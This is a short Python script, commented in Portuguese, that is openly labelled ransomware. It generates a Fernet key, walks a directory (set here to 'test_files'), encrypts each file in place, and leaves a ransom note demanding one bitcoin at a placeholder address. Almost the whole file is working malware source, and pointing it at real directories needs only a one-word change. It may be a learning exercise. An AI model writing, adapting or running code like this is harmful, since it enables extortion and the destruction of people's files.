from cryptography.fernet import Fernet
import os

# Gerar uma chave de criptografia e salva 
def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
        
# carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()


# criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados= file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# Encotrar arquivos para criptografar
def encotrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados\n")
        f.write("Envie 1 bitcoin para o endereco 2fhwaubaiwda231343jsadbw \n")
        f.write("Depois disso, enviaremos a chave para voce recuperar sues dados\n")

# Execucao principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encotrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executad! Arquivos criptografados")

if __name__=="__main__":
    main()